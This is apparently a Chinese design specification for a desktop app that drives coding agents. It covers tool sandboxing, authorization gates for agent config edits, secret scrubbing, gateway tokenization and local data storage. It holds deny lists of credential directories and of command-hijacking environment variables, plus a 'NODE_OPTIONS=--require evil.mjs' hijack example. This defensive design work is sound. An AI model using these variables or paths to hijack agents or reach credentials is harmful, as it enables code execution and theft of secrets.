- **agent_report 工具**:按需读取 `~/.kaya/terminal/<tab_id>.log` 尾部(默认 64KB,上限 256KB),是 terminal_read 窗口的扩大,同一信任等级。隐私不变量:输出先经 AnsiCleaner 还原终端行覆写(\r / ESC[K / \x08 / 折行拼接,防 zsh 重绘把 secret 切碎)、后过 output scrub(~30 类 secret/PII 正则 + PEM 整块 redact);顺序有测试锁死。

**list_dir 目录列举(沙盒 + 凭证目录硬拒)**:chat 的 `list_dir` 工具只能列举 `cwd ∪ home ∪ ~/.kaya/` 并集内的目录(canonicalize 后逐组件前缀比较,符号链接逃逸一并拒),且**只回文件名、不回内容**。2026-10-04 起 home 下的凭证目录(`~/.ssh` / `~/.aws` / `~/.gnupg` / `~/.docker` / `~/.kube` / `~/.azure` / `~/.password-store` / `~/.config/gh` / `~/.config/gcloud` / `~/Library/Keychains` 及其任意子目录)**硬拒**(此前防护只是工具描述里的 prompt 级请求)——枚举即信息泄露:知道 `id_rsa` 存在,攻击者就能在后续调用里定点。

**Agent 配置文件读写(2026-08-17,P2-F1;codex 2026-09-08)**:chat 的 `agent_config` 工具可读取/修改四个受支持编程 agent 的 CLI 配置文件:claude-code → `~/.claude/settings.json`、kimi-code → `~/.kimi-code/config.toml`、opencode → `~/.config/opencode/opencode.json`、codex → `$CODEX_HOME/config.toml`(CODEX_HOME,缺省 `~/.codex`)。
- **读取**:`action="read"` 返回的内容先做键名脱敏(key/token/secret/password 命名的键只回前 4 字符 + `***`),再整体过一遍 secret scrubber 兜底(非敏感键名下的 secret 也不会发给模型)。
- **修改需显式授权**:`action="edit"` 是持久写入——每次修改都必须经你在对话中的授权卡片确认后才落盘;授权卡片只展示目标文件路径与待合并的顶层**键名**(patch 的值可能含密钥,从不上卡片、不进事件)。授权存内存、绑定 (会话, agent),新聊天会话会重新询问,app 重启清空。未授权时模型只收到「等待用户确认」的提示,不会写入任何字节。
- **写前备份**:每次写入先把旧版本备份为 `<file>.bak`;深合并保留 patch 未提及的既有字段。
- **执行/提权类顶层键一律拒绝(按 agent 的拒键表,v2.1.10 起按 agent 区分;codex 表 2026-09-08)**:这类键可在 agent 后续运行时装订任意命令、或整体关掉 agent 自己的权限闸,经本工具的合并请求会被直接拒绝(连授权卡片都不会出现),需你手动编辑配置文件。拒键表:claude-code → `hooks` / `statusLine` / `apiKeyHelper` / `enabledPlugins` / `permissions`;opencode → `hooks` / `plugin` / `mcp`;codex → `hooks` / `approval_policy` / `sandbox_mode` / `sandbox_workspace_write` / `rules` / `mcp_servers` / `notify` / `projects`;kimi-code 及其它 agent 保留通用 floor `hooks`。
- **模型身份键同样一律拒绝(2026-09-10)**:claude-code 的 `model` / `modelPicker` / `effortLevel` 与 `env` 子表 16 键(`ANTHROPIC_BASE_URL` / `ANTHROPIC_MODEL` / `ANTHROPIC_AUTH_TOKEN` / `ANTHROPIC_API_KEY` / `ANTHROPIC_SMALL_FAST_MODEL` / `ANTHROPIC_DEFAULT_{OPUS,SONNET,HAIKU}_MODEL` / `ANTHROPIC_DEFAULT_{OPUS,SONNET,HAIKU}_MODEL_NAME` / `CLAUDE_CODE_MAX_CONTEXT_TOKENS` / `ANTHROPIC_DEFAULT_{OPUS,SONNET,HAIKU}_MODEL_SUPPORTED_CAPABILITIES` / `CLAUDE_CODE_EFFORT_LEVEL`,大小写不敏感、按点分路径点名)、kimi-code 的 `providers` / `models` / `default_model`、opencode 的 `provider` / `model`、codex 的 `model` / `model_provider` / `model_providers` / `model_catalog_json` / `model_reasoning_effort` —— 同样在授权闸之前整次拒绝,文件与 `.bak` 都不被触碰。模型配置的统一入口是模型库(设置 → 模型库),agent 配置文件是库条目的投影,只由 kaya 收敛写入;拒绝文案指向模型库,不引导用户手编配置文件。codex 的 `model_providers` 由此整表拦下,原先单独兜底的嵌套拒键 `model_providers.<id>.auth`(2026-09-08 终审)已被它吸收、随之删除(不留死代码;`denied_patch_nested` 保留为扩展点,当前恒 `None`)。授权落库命令 `agent_config_edit_respond` **有意不接**这类拒键:它们在工具层授权闸之前就被拒、永远不会进入 grant 集合,不接是为了不改变安全闸「已批准键集合」的语义。`action="read"` 不受影响 —— 排查配置问题时模型仍能看到当前生效的 base_url / model。
- **危险环境变量同样一律拒绝(2026-10-04 review M2;独立评审 I5 补键)**：授权按**顶层键集**绑定 —— 卡片上批准一次 `env`，模型此后即可写任意子键值；`env` 子表的危险变量名（`NODE_OPTIONS` / `NODE_PATH` / `DYLD_INSERT_LIBRARIES` / `DYLD_LIBRARY_PATH` / `LD_PRELOAD` / `LD_LIBRARY_PATH` / `PATH` / `BASH_ENV` / `ENV` / `PYTHONSTARTUP` / `GIT_SSH_COMMAND` / `GIT_SSH` / `GIT_EDITOR` / `EDITOR` / `VISUAL`，大小写不敏感、全 agent 通用、按点分路径点名）是代码执行 / 命令劫持通道（`NODE_OPTIONS=--require evil.mjs` 对 Node 系 agent 启动即执行；`GIT_SSH_COMMAND` 把下一次 git fetch/push 变成任意命令执行），与身份键同一检查点（授权闸之前整次拒绝，`apply_patch` 兜底，文件与 `.bak` 都不被触碰）。与模型身份键的区别：这些键没有 kaya 管理入口，拒绝文案引导**手动编辑**。模型库同步路径不经 `apply_patch`（生产唯一调用方是 agent_config 工具），不受影响。**已知边界**：该表是枚举式，不穷尽所有执行面 —— `PYTHONPATH` / `PERL5LIB` / `RUBYLIB` 的 module shadowing 对当前内置 agent（Node/Rust 系）无执行面，暂未列入；方向是 fail-closed 增量补，发现新通道即加。
  - **边界(2026-09-10 终审,如实说明;2026-10-04 更新)**:`env` 子键的身份键检查是**白名单式拒绝** —— 只拒上表枚举到的那 16 个,其余 `env.*` 子键仍可写(例如 `ANTHROPIC_BEDROCK_BASE_URL` / `ANTHROPIC_VERTEX_BASE_URL` / `CLAUDE_CODE_USE_BEDROCK` / `CLAUDE_CODE_USE_VERTEX` / `CLAUDE_CODE_PROVIDER_MANAGED_BY_HOST` —— 这些能改走 Bedrock / Vertex 端点或改变供应商归属,理论上属同类风险,但把它们扩成「`env` 前缀规则」是改变安全表语义的改动,应独立决策,不在本次收敛内)。2026-10-04 起另有一张**危险变量名拒表**(上一条,`denied_dangerous_env_key`)与身份键表并行,覆盖代码执行类变量。另一个如实说明:授权卡片只列**顶层键名**(这里就是 `env` 一个词),**不会**展开子键 —— 因此一次获批的 `env` 合并请求,其子键对你是不可见的。要收紧身份键边界时,先改 `denied_model_identity_keys` 的枚举,再同步这张表。
- **审计**:每次授权请求与每次成功写入各记一条本地 App 日志(`~/.kaya/logs/`,含 agent、文件路径、合并的顶层键名——**绝不含值**)。
- **命令行版(kaya-cli)**:无授权卡片界面,`edit` 一律自动拒绝并提示你手动编辑;`read` 可用且走同一脱敏管道。

**Agent 安装/更新/卸载(agent_manage,2026-08-21;卸载 2026-08-27)**:chat 的 `agent_manage` 工具是 Agents 面板「安装 / 更新 / 卸载」按钮的**聊天等价物**——你说「帮我装 claude-code」时,模型经它发起与面板按钮完全相同的后台任务(同一单任务闸、同一事件流、同一 App 日志)。
- **只执行 catalog 固定命令**:工具参数只有 `action`(status/install/update/uninstall 枚举)和 `agent_id`(内置 catalog 白名单校验),**没有任何自由命令参数**;实际执行的命令(npm/brew/script)完全由编译期内置 catalog 决定,模型无法注入自己的 shell。
- **为什么不经 run_shell 五道关卡**:那五道关卡(policy gate / safety gate / execute 隔离等)防的是 LLM 生成的 shell 文本;本工具没有 LLM 生成的命令,也没有用户数据外发面——不读任何文件内容、输出只有安装状态文本(且照常过 output scrub)。`status` 的探测方式与 Agents 面板同源(本机 PATH 探测 + `--version`,数据不出本机)。
- **卸载的额外边界**:只支持 npm/brew 管理的安装,且带归属校验(不是该管理器装的不卸,防误删手动安装);script(curl|bash)装的没有反向操作,工具直接拒绝并引导按官方文档手动卸载;卸载只移除程序本体,不碰配置文件与历史数据。面板侧「卸载」按钮另有确认对话框;chat 侧沿用「用户明确要求」约束,无授权卡片。
- **触发前提**:system prompt 硬约束「仅当用户明确要求时才 install/update/uninstall」;`install`/`update`/`uninstall` 只是把任务交给后台引擎后立即返回,完成与否由前端 toast 通知,动作本身落本地 App 日志(`~/.kaya/logs/`,含 agent、动作、渲染出的完整命令)。
- **安装输出行先脱敏(R3,2026-08-31)**:子进程 stdout/stderr 的每一行进尾部缓冲与前端事件前,先过与工具输出同级的 secret scrub(install hook 输出不可控,可能携带 token / 带凭据 URL)。

**既有占位符保护与映射唯一性(2026-10-26,spec §7.1)**:多轮对话历史会原样重放上一轮出站给上游的令牌。令牌若被自动规则二次令牌化,就会形成 `真值 → A → B` 令牌链(模型每轮看到不同替身,响应还原只能回到上一层)。故出站令牌化前先识别**既有占位符**并原样保留:
- 受保护候选 = ① 活跃 vault 与淘汰恢复历史里已有的自动生成 token(全量);② 用户令牌表中**本身会被自动规则命中**的目标 token。空 token、空白 token 与不会命中自动规则的普通别名不进受保护集合;普通别名只用于收集本请求的恢复引用。vault token、受保护用户 token 与普通别名分三层 Aho-Corasick LeftmostLongest 扫描,优先级依次降低;低优先级命中与高优先级 protected spans 重叠时丢弃,较早或更长的用户 alias 也不能遮蔽 vault token。请求引用与响应恢复共享边界:字母数字直接相连,或经 `._@-` 连接到另一侧字母数字时不认定为独立 token;独立句号、Markdown 下划线、独立连字符等句读不阻断。完整落在既有占位符内的自动命中被丢弃;外层 secret 命中若还覆盖占位符之外的内容,则以 `kaya_gateway_protected_secret_overlap` 拒绝请求(400,不转发上游)。
- `token → 真值` 必须唯一:用户配置在写入时拒绝(落盘前校验),运行期自动登记发现同一令牌指向不同真值时**fail-closed** —— 当前请求以固定哨兵 `kaya_gateway_token_conflict` 被拒(400,**不转发上游**),旧映射不被静默覆盖。冲突的 app_log 只记类别与 agent,**不记令牌 / 真值**;错误体同样不含令牌 / 真值。
- 不同令牌若按恢复边界存在包含或交叉重叠,也属于同一冲突:用户表写入、vault 登记和最终恢复快照分别校验,不能靠最长匹配猜真值。快照校验仅对存在内部恢复边界的令牌检查其包含的其他令牌，交叉冲突要求两条令牌均有内部恢复边界。旧版本残留的歧义映射同样在上游前拒绝。
- 字面映射嵌入标识符时,保留指定替身并登记完整可恢复单元(如 `secret → prod` 在 `mysecret` 中生成 `myprod → mysecret`),同单元内多个命中合并为一条令牌化事实。单元扩展与引用/恢复共用左右边界,只吸收连接标识符的标点,留下句号、Markdown 下划线和独立连字符;普通与带句读形式可在同请求或跨请求并存。历史重放保护完整单元,不放宽短 token 的恢复边界,无关的更长标识符不会被误改。 请求侧引用匹配先按最多 8 字节的令牌前缀预筛，再编码边界，各优先级只搜索更高优先级保护范围之外的区间。前缀表输入限 64 KiB，超限回退首字节预筛。
- **还原快照合并恢复历史与用户令牌表**:还原快照 = 活跃 vault + 淘汰恢复历史 + 用户令牌表的反向映射;用户表条目**不占用**自动 vault 的淘汰池,也**不覆盖**既有映射(同令牌指向不同真值 → 同样 400 fail-closed)。
- Responses 服务端续会在同一映射代次共享内存中的只读恢复匹配表。新映射发布后，已开始的响应继续使用各自的旧快照。普通请求仍只使用当前请求引用的映射。匹配表在阻塞工作线程准备，恢复滑窗和记账按响应独立维护。
- 较长字段与较大用户令牌表可先用有界字面集合筛选出现过的真值，再按原有顺序进行逐项字面匹配。索引无法构建时直接逐项匹配。用户别名的自动规则分类随用户表更新，vault 代际变化时可复用。

---

## 8. 本地数据存储

**本机状态都保存在用户机器上**,不自动云同步;登录后的使用情况心跳与经明确同意的云端 Token 用量上传是独立上传通道。

| 数据 | 位置 | 谁写 | 保留期 |
|---|---|---|---|
| UI 状态(消息 / 设置) | `localStorage` key `kaya` | 前端 Zustand persist | 用户主动清;**设置页「配置优化」的内联分析回合消息带 `hiddenInChat` 标记照常持久化与审计,只是不在对话面板上屏**(2026-10-22,审计已记脱敏后正文,口径不变);v69/v70 persist 迁移移除了废弃的 `peerHostRequests` 台账并将未终结占位标为结果未知提示,但历史已写入 `localStorage` 的旧版跨机对话消息不会随功能退场自动清除,需由用户手动清空站点存储或清理对应会话 |
| LLM 上下文 | `~/.kaya/conversations/c_*.json` | Rust `ConversationStore` | 用户主动清;历史旧版跨机对话留存的会话文件（如 `c_peer_*.json`）不会随单脑 `v2` 退场自动删除,需由用户在应用中删除会话或手动移除对应文件 |
| 协调事件与项目元数据 | `~/.kaya/coordination/work.sqlite3`(含 WAL / SHM / gate-epoch sidecar) | Rust Coordination Engine(单写者 actor,2026-11-02 阶段一) | 用户主动清;文件与 sidecar 0o600、目录 0o700;**只存事件 ID / 脱敏引用、Decision / Disposition、Source 游标、实例代际与 canonical / observed 项目路径**,不存用户正文、终端输出、env 或 secret;控制面拒写、IM 敏感拒读(且跨机节点无通用文件读取入口)、诊断导出排除;保留 Source 去重身份,不静默清理游标;任务调度权保持 legacy |
| 项目能力授权与快照 | 同一 `~/.kaya/coordination/work.sqlite3` 的 `project_access_grants` / `capability_snapshots` 表 | Rust CapabilityRegistry(2026-11-02 阶段二;仅本机用户显式接入 / 刷新 / 撤回命令可写) | 撤回对应 `(project, agent)` 即删除该快照;授权根路径、白名单 declared 标量、能力名称 / 类型 / 作用域 / 调用语义、相对来源路径与内容 SHA-256;不存规则 / 技能正文、description、MCP 参数、env、provider 配置或 secret;扫描失败保留旧快照但标 degraded 且有效能力为 unknown;不推进 work_revision、不改变 legacy 任务调度权 |
| 审计日志 | `~/.kaya/audit/s_*/events-*.jsonl`(2026-10-08 起 0o600 原子创建 + 目录 0o700,旧 0644 文件追加时收紧——此前审计是唯一漏设权限的落盘域) | 前端 `recordEvent` (Rust 调 fs) | 用户主动清 |
| Debug capture(可选) | `~/.kaya/debug/s_*/turn-N.json` | Rust debug module | dev-only,默认关 |
| App 诊断日志 | `~/.kaya/logs/app-YYYY-MM-DD.jsonl` | Rust `app_log`(前端 `snapshotCursor` 光标诊断探针;2026-08-26 起渠道重连错误按变化去重落盘,tag `channel` —— Windows GUI 构建无 stderr,这是该平台唯一留痕) | 手动清理 7 天前(菜单 → 应用日志);文件 0o600;**内容仅诊断元数据**(DOM/CSS 状态、计数、字节长度;渠道连接错误文本含主机名/错误描述,URL query/fragment 已脱敏不落 ticket),不含 PTY 输出/键入/secret |
| 终端滚动历史 | `~/.kaya/terminal/<tabId>.log` | Rust scrollback append(round-89) | 原始日志的 10MB cap + truncate-to-75% 轮转、权限与 tab 关闭即删均不变;重启时每份快照只读原始日志尾部最多 10MiB,内存中同时最多 32 项,vt100 投影网格最多 1000 行 / 1000 列且可见区最多 500000 cells,非法 IPC 尺寸在投影前拒绝;纯文本投影按 512KiB 分块读取并在 done / discard 时释放;不新增正文持久化或外发,静态历史不进入 LLM / peer / 审计 / debug dump |
| Per-tab shell 历史 | `~/.kaya/history/<tab_id>.history` | Rust per-tab HISTFILE(round-111);Windows 移植 Phase 2 起 Windows 会话为 PSReadLine `HistorySavePath`(per-tab init.ps1 注入,等价 HISTFILE 机制) | tab 关闭 merge 回全局历史(macOS 为 `~/.zsh_history`,Windows 为 kaya 自管的 `global.history`,见 `history/io.rs`);文件 0o600 |
| 登录令牌(refresh_token) | 系统钥匙串(macOS:2026-10-21 起统一条目 `com.kaya.byok` / `vault` 的 `authv:<variant>:refresh_token` 字段,全 secret 单 item = 启动至多 1 次钥匙串授权;Windows:variant service `com.kaya.auth` 等单条目,不变) | Rust `auth_tauri`(round-137/138,只写 refresh_token;2026-10-21 起经 `secret_tauri::auth_token_*` 落统一条目) | 登出 / 401 清理删除;access_token 不持久化(仅内存,15min TTL) |
| API Key(自备 key / 模型库 provider) | 系统钥匙串(macOS Keychain / Windows 凭据管理器;单条目 JSON map,字段名 `llm_api_key_<provider id>`;macOS 2026-10-21 起与登录令牌 / OAuth 同存统一条目 `com.kaya.byok` / `vault`;Apple Silicon 另在同一 vault 内保存内部端点绑定与水位槽 `llm_api_key_:endpoint_v1:*`) | `src/lib/secrets.ts`(`secret_set/delete/get`)+ Rust `secret_tauri`(白名单 `^[a-z0-9_]{1,64}$`,通用 `secret_set`/`secret_delete` 拒收 `llm_api_key_p_*`——须经 `model_library` 事务维护;内部绑定与水位槽 `llm_api_key_:endpoint_v1:*` 仅由 `ProviderVault` 独占维护,通用 IPC 与内部 `secret_*_sync` 均拒收)与 `model_library`(库 upsert 时吸收) | 用户主动清(删模型库 provider 连带删 key 与对应绑定);**不落 localStorage、不落库文件** —— localStorage 只写空串 scrub(v30 起) |
| OAuth token 包(模型库 provider;access / refresh / expires_at / device_id / 仅 ChatGPT 可选 account_id) | 系统钥匙串(同一后端;macOS 2026-10-21 起为统一条目 `com.kaya.byok` / `vault` 的 `llm_oauth_<provider_id>` 字段(旧独立条目首读惰性迁移);Windows 维持**独立逻辑键** `llm_oauth_<provider_id>` + generation manifest + 分片 + 每片 SHA-256 不变(提交 manifest 是唯一原子切换点);命名空间 `com.kaya.byok` 默认**不分 region / variant** —— dev / intl 构建可读同一凭据,两个 variant 同时运行时互删凭据会互相踢下线;**WorkTree isolated dev profile 是显式例外**:`npm run tauri:dev:isolated` 的合法 debug profile 把登录令牌 / BYOK / OAuth / tavily / 渠道凭据统一放到 `com.kaya.byok.dev.<profile>` 与对应 dev auth service,不读取或迁移正式版 / 旧共享 dev 凭据,prod 条目与 namespace 不变) | Rust `secret_tauri::oauth_token_{get,set,delete}_sync`(由壳层 `provider_auth` / `provider_oauth` 调用) | 「退出登录」/ 删除 provider 即删除;refresh 被上游 401·403 拒绝只置**纯内存** expired 标记(token 包保留,重新登录覆盖);access token 另在 `AuthRuntime` 内存缓存(重启可靠 keychain 重读;临期 <300s 先 refresh);**不落 localStorage、不落库文件、不进 IPC / 日志 / 审计 / debug dump**;通用 `secret_get/set/delete` 显式拒收 `llm_oauth_*`。已知边界:refresh 成功后若 keychain 写入失败,新 token 只在内存(本进程继续可用),重启后 keychain 里可能是已被轮换作废的旧 refresh token → 需要重新登录(用户不会收到单独提示)；macOS 新版删除与 legacy 源清理在同一 vault 文件锁内，清理失败返回固定错误并可重试，不宣称登出完成；未知 schema 拒写，不清 legacy 源 |
| 统一模型库(provider 定义,**不含 key**) | `~/.kaya/model-library.json` | Rust `model_library`(命令 `model_library_list/upsert/delete`;Settings「模型库」 与 Agents 面板同源读写) | 用户主动删;**v2(2026-10-16 供应商分层)两层结构:一个 provider 携带三个可选协议端点(chat / anthropic / openai,端点不含 key、不再带 model)+ 一份模型清单(`models`:模型 id + enabled / vision / protocols / capabilities / 网关别名 slug)+ provider 级 `extra_headers`(自定义出站头,值是准敏感数据:随本文件落盘 0o600,但绝不进 app_log / 审计 / debug dump / LLM 上下文 —— 见 §7.11 批次一新增面)**;v1 库文件(version 缺省 / `entries` 形状)首个库命令自动迁移(v2 + 顶层 `bindings` 改写,迁移前留底 `<store>.migrated-v1-<ts>`,copy 先留底再原子改写,非 rename;另有一项**一次性迁移**(2026-10-28)把旧在线发现写下的 auto 行协议白名单(`protocols:["chat"]` 等单元素形状)清成「继承 Provider 全部启用端点」,**有实际清理时**才留底 `<store>.migrated-protocols-<ts>`(同名不同前缀,与 v1 留底互不覆盖),留底同样 0o600、只留本机、用户可自行删除;没有模型行被清理时，库文件仍会因完成标记及 JSON 重排而重写，不额外保留这份专用整库副本;keychain 键 `llm_api_key_<m_id>` → `llm_api_key_<p_id>` 两阶段搬移:先写新键 → 提交 v2 库文件 → 再删旧键,崩溃或删旧失败最多留下孤儿旧键,**任一时点至少一份可用凭据,不丢 key**)。旧 `~/.kaya/agent-providers.json`(曾**明文**存 key)首启自动迁移:key 上收 keychain、原文件改名为 `agent-providers.json.migrated`(残留明文可由用户自行删除)。文件 0o600 原子写 + 旧权限收紧,复用 `write_with_backup`(即 2026-08-20 review C3 的同一实现) |
| 模型库能力源 clock | `~/.kaya/model-library.json.gate-epoch` | Rust `model_library` 保存漏斗与正式能力快照读取器 | 固定 inode、0o600，只含格式与原子计数；保存前后撤销旧源票，保存中不能签出新票；运行期间禁止删除、原子替换或重置。文件族及匹配通配形态控制面拒写、IM 敏感拒读（且跨机节点无通用文件读取入口）、诊断导出排除；不含模型目录、用户内容或凭据 |
| 模型库 ↔ agent 绑定记录 | `~/.kaya/model-library.json` 顶层 `bindings` | Rust `model_library` 命令层编排(adopt / sync) | 用户主动删;provider 被删 / 绑定模型被摘 / 协议端点被摘掉即随之清除;**只存 `agent_id → {provider_id, model_id, via_gateway, kaya_managed?}` 映射,不含任何密钥**(2026-09-10 agent 绑定;2026-10-16 升级为 provider + model 两级) |
| IM 渠道会话映射 | `~/.kaya/channels/sessions.json` | Rust channels 模块(v2.1.0,IM 平台用户 ↔ 本机会话,只含元数据、不含消息正文) | 用户主动清;文件中可能仍保留 pre-v2 旧版跨机对话（如 `peer:` 前缀）的历史会话映射,单脑 `v2` 退场后不再读写该跨机映射且不会自动擦除既有本地记录,如需彻底清除请手动编辑或删除 `~/.kaya/channels/sessions.json` |
| IM 镜像目标 | Apple Silicon 上为 `~/.kaya-host/channels/mirror-v1-<摘要>.json`，其他平台位于 `~/.kaya/channels/` | 对应渠道身份下最近一次准入的聊天 | 停止渠道后移除记录，重启后等待下一条准入消息。 |
| 远程访问设备身份 | Apple Silicon Mac 上的 `~/.kaya-host/remote-access/device.json`（其他平台为 `~/.kaya/remote/device.json`） | Rust remote 模块(随机 ULID + 展示名 + `spa_enabled` 持久化开关,0o600 原子写;共享给 coordination 启动身份) | 用户主动清(删除后下次 app 启动重新生成 device_id;生成身份本身不启用 remote);**不含 token / ticket**(那些只在内存 / 钥匙串) |
| 跨机协同准入配置 | Apple Silicon Mac 上的 `~/.kaya-host/remote-access/peers.json`（其他平台为 `~/.kaya/remote/peers.json`） | Rust remote 模块(v2 schema:协同总开关默认关 + 每台设备 `off`/`observe`/`control` 权限及本机非 AGY Agent 圈定,0o600 原子写;损坏按默认关 fail-closed) | 用户主动清;**只存设备 id / 展示名 / 准入范围,不含任何密钥** |
| 定时任务(schedules) | `localStorage` key `kaya` | 前端 Zustand persist(v2.1.12,菜单 → 定时任务) | 用户主动删;**prompt 以原文留存本机** |
| 聊天临时图片(粘贴图片落盘) | `~/.kaya/tmp-images/<chat_session_id>/img_<uuid>.<ext>` | Rust attachments 模块(2026-10-02,粘贴图片 P2;0o600 原子写,session_id 白名单 `[a-zA-Z0-9_-]` 防路径逃逸) | **只活当次会话**:`/new` 删当次会话目录,app 重启 boot 清扫整个目录(不跨进程存活);用途是「发送给 agent」的路径交接(由被驾驶的编程 agent 自行读文件) |
| 跨 Agent ToDoList(todoList) | `localStorage` key `kaya` | 前端 Zustand persist(2026-09-21 跨 Agent ToDoList 重设计引入,v50;现 persist v72,取代 09-19 的 taskQueue slice) | pending/running/failed 条目用户主动删;**done 自 2026-10-10 起是持久状态:completedAt / verdictSummary / evidence 原文留存本机,完成区 FIFO 50 条**,直到用户「清空已完成」或逐条删除;**title / brief 等用户自有内容以原文留存本机**(与 tasks 投影同口径) |
| 模型网关(2026-10-13,§7.11) | `~/.kaya/gateway/`(`config.json` 端口持久化 / `owner.json` dev/prod variant 互斥锁 / `token.key` 内容寻址本机密钥 / `token-map.json` 用户令牌表 / `migrations.json` 迁移版本戳(只存一个整数版本号,零用户数据)) | Rust gateway 模块 + `gateway_tauri` 命令层 | 用户主动清;全部 0o600(原子写);`token.key` 删除 = 全量令牌失效(prompt 缓存 miss 一次,无内容泄露——真值不在令牌里);**令牌 → 真值的还原索引(vault)只在网关进程内存,永不落盘**;库条目的 API key 不进本目录(在系统钥匙串;网关启用期间**全量**条目 key 驻留网关进程内存,Phase 1.6 起) |
| PTY输入恢复序号 | WebView sessionStorage固定key kaya.pty.input-sequences.v1，最多128条 | 仅真实sessionId与十进制序号，不保存输入正文；Channel只返回固定结果码及可选high-water | 随WebView会话结束清除；元数据丢失时普通输入不自动重基，显式手动Ctrl+C才可恢复 |
| PTY 输出背压与诊断 | 无落盘：信用台账只在进程内存（per session 512 KiB / 1024 帧，global 16 MiB / 16384 帧） | Rust `parser_credit` / dispatcher 预留，前端 parser 完成后经 `shell_output_ack` 归还 | 随进程退出消失；单次 ACK 除单 range ≤1024 帧外，整单 range 条数与总帧数也受 per-session 帧预算（生产 1024）限制；malformed 只返回固定短码，不回显 seq / raw_bytes；parser 失败精确关闭与最终 EOF 旧会话 close 失败各只向既有 app_log 写 `parser-close-failed` / `eof-fallback-close-failed` 的 attempts / failures 计数（两个计数型 tag，其余路径不落盘），无 session id、路径或正文 |
| Agent Tune 脚本与 hook 状态(2026-10-14) | `~/.kaya/agent-tune/`(statusline / hook / notify 脚本,目录与脚本文件均 0o700)与 `~/.kaya/agent-state/<agent>-<session>.json`(0o600,同会话最新覆盖) | `agents::tune` 安装脚本;脚本由各家 agent 运行时触发(statusline 渲染 / hook 事件 / codex notify / opencode 插件)写状态文件(**2026-10-21 起 kimi-code 不再经 statusline 采集**——该条目已移除、官方内建 footer 交还,kimi 状态只经 hooks;claude-code statusline 不变);例外:opencode 插件文件(0o600)按 opencode 插件机制装进 opencode 自有插件目录,不在 agent-tune 下 | 脚本随「取消优化配置」从 agent 配置摘除引用(脚本文件本体留在 agent-tune,不被任何配置引用即惰性);状态文件无主动清理(单文件 <1KB,同会话覆盖写);**状态文件只含元数据**(agent_id / session_id / model / context_pct / cwd / event / ts),脚本契约明确**绝不写 prompt、消息文本、工具入参、文件内容**(codex notify payload 里的 message 字段解析后直接丢弃);读取侧 `agents::state_files` 只取 15min 内新鲜状态，忽略缺 session_id / unknown 的遗留共享条目；Python 缺会话时不读写状态文件。另有固定 `agent-tune/git-metadata-cache.json`（0o600，最多32项，正缓存5s/负缓存1s），仅存 cwd/root/git_dir/common_dir、定位时间与文件元数据指纹，不存 HEAD 正文、文件内容或 prompt；原子替换失败仅重新查询，缓存不增加任何网络出口 |
| agent 配置快照(2026-10-15,§8.2) | `~/.kaya/agent-config-snapshots/<agent_id>.json`(目录 0o700,文件 0o600 原子写) | Rust `agents::config_snapshot`(由模型库接入/撤除编排调用) | 接管首跳创建,撤除恢复成功即删;**内容含用户原值(含自配第三方网关的 base_url / token)**——「真实 key 不落盘」口径的明示例外,防护依赖 `~/.kaya` 域权限;快照内容绝不进日志/审计 |
| 网关隐私保护明细(2026-10-21,§8.4) | `~/.kaya/gateway/privacy-events.jsonl`(0o600) | Rust `gateway::privacy_log`(网关 server **按请求批量**写入;restore 滑窗命中补记) | schema v2(2026-10-26,九个可选诊断字段,旧行照读);实际编码 **32 MiB**（含恢复补丁） / 90 天查询窗口 / tokenized **5000** 条 + warned **独立 500** 条双池上限(过期 → 重复旧记录 → FIFO 的淘汰顺序;过期数据的物理清除随 FIFO 压实或用户清空触发);满额**按批淘汰**(tokenized 一次腾 500 条 / warned 一次腾 50 条),工具「网关隐私事件」可清空当前筛选或全部(**选择性清空只清明细,全量清空再连带清请求与兼容事件**);**含令牌化原文与替换后令牌**——第二条内容落盘明示例外,防护依赖 `~/.kaya` 域权限;明细查询不主动外发(不进审计流 / app_log / debug dump,不自动注入 LLM;桌面/CLI 显式 trusted-read 沿用既有授权与输出 scrub;IM 渠道回合及跨机读取不可达) |
| 网关请求事件流(2026-10-26,§8.4) | `~/.kaya/gateway/request-events.jsonl`(0o600,目录 0o700) | Rust `gateway::request_log`(每条进入 `before_request` 的 Content 类请求生成一条，写入受积压预算约束。`finish_once` 幂等，Drop 兜底 `client_aborted`) | 30 天查询窗口 / 20000 条 / 32 MiB 实际编码上限;**零内容**:保留 17 个原有结构化键并可附加阶段计时(request_id / 时间 / app 与规则版本 / agent / 路由 / 协议 / 流式 / 改写字段数 / 类别计数 / 既有占位符 / 媒体保真与拒绝 / 精确恢复 / 结局 / 上游状态),结构上无原文、令牌、完整字段路径或消息体;与明细共用同一内部 `privacy` 开关;**全量清空连带清,选择性清空不动**;诊断导出排除 |
| 网关兼容诊断事件流(2026-11-03) | `~/.kaya/gateway/compatibility-events.jsonl`(0o600,目录 0o700) | Rust `gateway::compatibility_log`(签名 thinking 协议完整性拒绝时一条,与请求事件共享 request_id) | 30 天保留 / 5000 条 / 32 MiB 实际编码上限;只有 15 个结构化键(schema / request id / 时间 / app 与规则版本 / agent / 路由 / 协议 / 固定协议字段路径 / 内容类型 / 命中类别 / 动作 / 决策原因 / 降级决策 / 重试结局),结构上无原文、令牌、真值、签名、base64、消息体或上游错误正文;与明细共用 `privacy` 开关;**全量清空连带清,选择性清空不动**;诊断导出排除本体及点后缀变体;只提供本机固定路径/打开命令,不上传 |
| Agent 原生状态感知安装状态(2026-11-23,第三条内容落盘明示例外) | `~/.kaya/agent-observation/`(`installations/<target_id>.json` 与 `automation-scopes.json` 0o600、`bin/<version>-<hash>/` helper、`backups/*.bak` 0o600、`collector.json`) | Rust `observation_install` 与 Collector `AutomaticContinuationFence` | 保存安装 consent(installation id / target / agent / 安装时诊断版本 / adapter_schema 与 contract_revision / revision / helper 路径与哈希)、精确所有权与配置旁 owner 记录、安装事务恢复副本、自动续接 scope 与未完成退休意图;**恢复副本可能包含用户配置中的秘密——第三条内容落盘明示例外**,防护依赖受限权限与 `~/.kaya` 域权限;只作本机恢复,绝不进日志 / IPC / 审计 / app_log / 诊断导出;原生事件投影与历史纯内存,无 prompt、命令、结果、路径或 env;统一只读状态投影(2026-11-23 阶段 2,全量与窄出口均纯内存)不新增盘上清单 |
| 桌面 Codex 共享 Home | `~/.kaya/codex/`（原生会话、记忆、索引和配置） | Rust `CodexRuntimeHost` / `SidecarLaunchPolicy` | 普通持久对话始终开启自动记忆。同一本机数据目录下的账号、项目和供应商共用记忆。切号回收旧进程和凭据，撤权停止项目访问，已学内容仍可被其他账号召回。会话和工具结果可能被提取、巩固并发送给新选择的模型。清空会清理所有账号共用的 Home 和生成来源，保留另存的 Kaya 会话历史。配置跨进程独占，目录 0o700、配置文件 0o600。个人终端不受影响。 |
